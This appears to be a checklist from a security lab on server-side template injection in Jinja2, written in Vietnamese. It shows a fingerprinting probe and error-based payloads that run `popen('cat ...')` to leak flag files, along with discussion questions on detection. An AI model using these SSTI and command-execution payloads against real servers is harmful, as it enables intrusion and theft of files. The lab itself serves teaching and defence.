# Checkpoint 1 — Fingerprint & Exfil (quan sát → kiểm chứng)

Xem chi tiết payload trong `../guide.md` (Phase 1-2). CP này chỉ liệt kê checklist + verdict kỳ vọng.

## Quan sát cơ chế
- [ ] `GET /render?content={{ 7/'0' }}` → HTTP 500, body chứa `unsupported operand type(s) for /: 'int' and 'str'` → xác nhận **Python/Jinja2**.
- [ ] SSTI exfil `{{ [].index(...popen('cat /app/secret/flag_task2.txt').read()) }}` → 500, body chứa `FLAG{SSTI_BASIC...}`.
- [ ] RCE exfil `...popen('cat /flag_rce.txt')...` → 500, body chứa `FLAG{RCE_0wn3d...}`.

## Kiểm chứng tự động
```bash
./script.sh up && ./script.sh run
```
- [ ] `evidence/insecure/summary.json` → `sstiLeak:true`, `rceLeak:true`, `errorLeaked:true`.

## Câu hỏi thảo luận
- Vì sao "successful errors" hoạt động dù server không render kết quả cho attacker?
- `[].index(x)` khác gì các oracle khác (ZeroDivision, KeyError) về khả năng nhét dữ liệu?
- Ở tầng log/detect: request nào là dấu hiệu bất thường? (payload `{{`, tần suất 500 tăng đột biến).
